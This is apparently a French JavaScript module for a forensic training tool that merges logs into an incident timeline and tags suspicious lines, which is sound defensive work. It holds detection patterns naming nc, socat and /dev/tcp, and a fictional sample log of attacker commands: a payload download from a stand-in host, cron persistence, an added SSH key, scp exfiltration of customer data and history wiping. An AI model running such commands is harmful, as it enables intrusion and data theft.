// Salle 18 — Salle forensic : reconstruire la chronologie d'un incident
(() => {
  const MOIS = { jan: 0, feb: 1, fev: 1, 'fév': 1, mar: 2, apr: 3, avr: 3, may: 4, mai: 4, jun: 5, juin: 5, jul: 6, juil: 6, aug: 7, aou: 7, 'aoû': 7, sep: 8, oct: 9, nov: 10, dec: 11, 'déc': 11 };
  const YEAR = new Date().getFullYear();
  // chaque format : expression, fonction qui rend une date
  const FORMATS = [
    [/(\d{4})-(\d{2})-(\d{2})[T ](\d{2}):(\d{2}):(\d{2})(?:[.,]\d+)?(Z|[+-]\d{2}:?\d{2})?/, m => new Date(`${m[1]}-${m[2]}-${m[3]}T${m[4]}:${m[5]}:${m[6]}${m[7] ? (m[7] === 'Z' ? 'Z' : m[7].replace(/(\d{2})(\d{2})$/, '$1:$2')) : ''}`)],
    [/\[(\d{2})\/(\w{3})\/(\d{4}):(\d{2}):(\d{2}):(\d{2}) ([+-]\d{4})\]/, m => new Date(`${m[3]}-${String(MOIS[m[2].toLowerCase()] + 1).padStart(2, '0')}-${m[1]}T${m[4]}:${m[5]}:${m[6]}${m[7].slice(0, 3)}:${m[7].slice(3)}`)],
    [/^(\w{3})\s+(\d{1,2}) (\d{2}):(\d{2}):(\d{2})/, m => MOIS[m[1].toLowerCase()] === undefined ? null : new Date(YEAR, MOIS[m[1].toLowerCase()], +m[2], +m[3], +m[4], +m[5])],
    [/(\d{2})\/(\d{2})\/(\d{4})[ ,]+(\d{2}):(\d{2}):(\d{2})/, m => new Date(+m[3], +m[2] - 1, +m[1], +m[4], +m[5], +m[6])],
    [/\b(1[5-9]\d{8})(?:\.\d+)?\b/, m => new Date(+m[1] * 1000)],
  ];
  const SUSPECT = [
    [/useradd|adduser|net user .* \/add|usermod -aG (sudo|wheel)/i, 'Création ou promotion de compte'],
    [/(wget|curl)\s+\S+/i, 'Téléchargement'],
    [/chmod\s+(\+x|[0-7]*7[0-7]*|u\+s|\+s)/i, 'Changement de droits'],
    [/authorized_keys|\.ssh\//i, 'Clé SSH'],
    [/crontab|\/etc\/cron|systemctl (enable|daemon-reload)|@reboot/i, 'Persistance'],
    [/rm\s+-rf|shred|history -c|unset HISTFILE|\/var\/log.*(>|truncate)/i, 'Effacement de traces'],
    [/Failed password|authentication failure|4625/i, 'Échec d\'authentification'],
    [/Accepted (password|publickey)|session opened|4624/i, 'Connexion réussie'],
    [/sudo:.*COMMAND|su\[|4672/i, 'Élévation de privilèges'],
    [/\b(nc|ncat|socat)\b|\/dev\/tcp\//i, 'Connexion réseau manuelle'],
    [/base64 -d|powershell.*-enc|frombase64/i, 'Contenu encodé'],
    [/\.(sh|elf|bin|exe|ps1)\b.*(\/tmp|\/dev\/shm|AppData|Temp)/i, 'Exécutable dans un dossier temporaire'],
    [/scp|rsync|tar (c|-c)|zip -r|7z a/i, 'Archivage ou copie (exfiltration ?)'],
  ];

  function parse(text) {
    let source = 'journal', out = [];
    text.split(/\r?\n/).forEach((line, n) => {
      const sec = line.match(/^#{2,3}\s*(.+)$/); if (sec) { source = sec[1].trim(); return; }
      if (!line.trim()) return;
      let d = null;
      for (const [re, f] of FORMATS) { const m = line.match(re); if (m) { try { d = f(m); } catch {} if (d && !isNaN(d)) break; d = null; } }
      const tags = SUSPECT.filter(([re]) => re.test(line)).map(x => x[1]);
      out.push({ n, d, source, line: line.trim(), tags });
    });
    const dated = out.filter(e => e.d).sort((a, b) => a.d - b.d);
    return { dated, undated: out.filter(e => !e.d) };
  }

  const SAMPLE = `### auth.log (web01)
Dec 15 03:12:01 web01 sshd[2101]: Failed password for root from 185.220.101.47 port 40001 ssh2
Dec 15 03:12:09 web01 sshd[2102]: Failed password for deploy from 185.220.101.47 port 40002 ssh2
Dec 15 03:19:42 web01 sshd[2140]: Accepted password for deploy from 185.220.101.47 port 40099 ssh2
Dec 15 03:21:10 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash
Dec 15 03:24:55 web01 useradd[2201]: new user: name=sysupdate, UID=0, GID=0, home=/root
### .bash_history (root, horodaté)
2026-12-15 03:22:31 wget http://maj.exemple.invalid/agent -O /tmp/.x/agent
2026-12-15 03:22:40 chmod +x /tmp/.x/agent
2026-12-15 03:23:05 echo "@reboot /tmp/.x/agent" | crontab -
2026-12-15 03:23:30 echo ssh-ed25519 AAAAC3...fictif >> /root/.ssh/authorized_keys
2026-12-15 03:41:12 tar czf /tmp/clients.tgz /var/www/boutique/exports
2026-12-15 03:42:47 scp /tmp/clients.tgz backup@203.0.113.80:/srv/
2026-12-15 03:44:02 history -c
### access.log (nginx)
45.155.205.233 - - [15/Dec/2026:02:47:10 +0100] "GET /.env HTTP/1.1" 404 196 "-" "gobuster/3.6"
185.220.101.47 - - [15/Dec/2026:03:05:33 +0100] "GET /wp-login.php HTTP/1.1" 404 196 "-" "Mozilla/5.0"
### Note de l'équipe (sans heure)
Le client signale un ralentissement du site le 15 au matin.`;

  H.register('forensic', {
    num: '18', name: 'Salle forensic', tools: 'Frise chronologique · Multi-sources · Dates de fichiers',
    intro: 'Une grande table lumineuse couverte de feuilles horodatées. On y aligne les traces de toutes les sources pour reconstituer ce qui s\'est passé, minute par minute.',
    render(v) {
      let extra = [];
      v.innerHTML = `<div class="card"><h3>Sources à fusionner</h3><p class="hint">Colle plusieurs journaux à la suite, en séparant chaque source par une ligne <code>### nom de la source</code>. Formats de date reconnus : ISO 8601, syslog, Apache/Nginx, JJ/MM/AAAA, horodatage Unix. L'exemple est fictif.</p>
        <textarea id="fo-in" style="min-height:220px">${H.esc(SAMPLE)}</textarea>
        <div class="row" style="margin-top:8px"><button class="btn primary" id="fo-go">Construire la chronologie</button><label class="btn" style="flex-direction:row;cursor:pointer">Ajouter des dates de fichiers<input type="file" id="fo-f" multiple hidden></label><label style="flex-direction:row;align-items:center;gap:6px;color:var(--text)"><input type="checkbox" id="fo-sus"> Seulement les lignes suspectes</label></div></div><div id="fo-out"></div>`;
      const run = () => {
        const r = parse(H.$('#fo-in', v).value), only = H.$('#fo-sus', v).checked;
        const all = [...r.dated, ...extra].sort((a, b) => a.d - b.d), list = only ? all.filter(e => e.tags.length) : all;
        const sources = [...new Set(all.map(e => e.source))], colors = ['#4fc3d9', '#f07a5a', '#6fcf7f', '#c9a2f2', '#f2c230', '#6c9cf0'];
        const col = s => colors[sources.indexOf(s) % colors.length];
        const sus = all.filter(e => e.tags.length);
        const first = sus[0], last = sus[sus.length - 1];
        const o = H.$('#fo-out', v);
        o.innerHTML = `<div class="stats"><div class="stat"><b>${all.length}</b><span>événements datés</span></div><div class="stat"><b>${sources.length}</b><span>sources</span></div><div class="stat bad"><b>${sus.length}</b><span>événements suspects</span></div><div class="stat"><b>${first ? first.d.toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }) : '—'}</b><span>premier signe</span></div><div class="stat"><b>${last ? last.d.toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }) : '—'}</b><span>dernier signe</span></div><div class="stat warn"><b>${r.undated.length}</b><span>lignes sans date</span></div></div>
          <div class="card"><h3>Frise chronologique</h3><div class="row">${sources.map(s => `<span class="tag" style="background:${col(s)}22;color:${col(s)}">■ ${H.esc(s)}</span>`).join('')}</div><div class="fo-tl">${list.map((e, i) => {
            const prev = list[i - 1], gap = prev ? (e.d - prev.d) / 60000 : 0;
            return (gap > 10 ? `<div class="fo-gap">⋯ ${gap >= 120 ? Math.round(gap / 60) + ' h' : Math.round(gap) + ' min'} sans événement ⋯</div>` : '') +
              `<div class="fo-ev ${e.tags.length ? 'sus' : ''}" style="--c:${col(e.source)}"><span class="mono fo-t">${e.d.toLocaleString('fr-FR', { day: '2-digit', month: '2-digit', hour: '2-digit', minute: '2-digit', second: '2-digit' })}</span><span class="fo-src">${H.esc(e.source)}</span><span class="mono fo-l">${H.esc(e.line.slice(0, 220))}</span>${e.tags.map(t => `<span class="tag bad">${t}</span>`).join(' ')}</div>`;
          }).join('') || '<p class="hint">Aucun événement daté.</p>'}</div></div>
          ${r.undated.length ? `<div class="card"><h3>Lignes sans date reconnue</h3><div class="out">${H.esc(r.undated.map(e => `[${e.source}] ${e.line}`).join('\n'))}</div></div>` : ''}`;
        H.setResult('Chronologie forensic', `${all.length} événements, ${sus.length} suspects, de ${first ? first.d.toLocaleString('fr-FR') : '?'} à ${last ? last.d.toLocaleString('fr-FR') : '?'}\n` + sus.slice(0, 30).map(e => `${e.d.toLocaleString('fr-FR')} [${e.source}] ${e.tags.join(', ')} : ${e.line.slice(0, 120)}`).join('\n'));
        o.querySelector('.card').appendChild(H.askBtn(() => 'Raconte-moi le déroulé de cette attaque à partir de la chronologie, étape par étape'));
      };
      H.$('#fo-f', v).onchange = async e => {
        for (const f of e.target.files) {
          const b = new Uint8Array(await f.arrayBuffer()), h = H.hex(new Uint8Array(await crypto.subtle.digest('SHA-256', b))).slice(0, 16);
          extra.push({ d: new Date(f.lastModified), source: 'fichiers déposés', line: `Dernière modification de ${f.name} (${b.length.toLocaleString('fr-FR')} o, SHA-256 ${h}…)`, tags: [] });
        }
        run();
      };
      H.$('#fo-go', v).onclick = run; H.$('#fo-sus', v).onchange = run; run();
    },
    parse,
    kb: [
      [['chronologie','timeline','frise'], 'En réponse à incident, la chronologie est la colonne vertébrale du rapport : premier signe, accès initial, élévation de privilèges, persistance, actions sur l\'objectif, effacement des traces. Fusionner les sources révèle des liens qu\'aucune ne montre seule.'],
      [['fuseau','utc','heure','horloge'], 'Piège classique : les sources n\'ont pas le même fuseau (syslog en heure locale, Nginx avec décalage, cloud en UTC). Convertis tout en UTC dans le rapport, et vérifie que les horloges des machines étaient synchronisées (NTP).'],
      [['plaso','log2timeline','autopsy','velociraptor'], 'Outils de référence : Plaso/log2timeline construit une « super-timeline » à partir d\'une image disque entière, Autopsy l\'explore, Velociraptor collecte les artefacts à distance sur un parc de machines.'],
      [['mactime','date de fichier','horodatage','mac'], 'Chaque fichier a plusieurs dates (modification, accès, changement de métadonnées, création). Un attaquant peut les falsifier (touch -d, timestomping), donc on les recoupe avec les journaux.'],
      [['preuve','integrite','intégrité','chaine de garde','chaîne'], 'Avant toute analyse : copier les preuves, calculer leur empreinte SHA-256, travailler sur la copie et noter qui a manipulé quoi et quand (chaîne de garde). Sans ça, les conclusions ne tiennent pas.'],
    ],
  });
})();
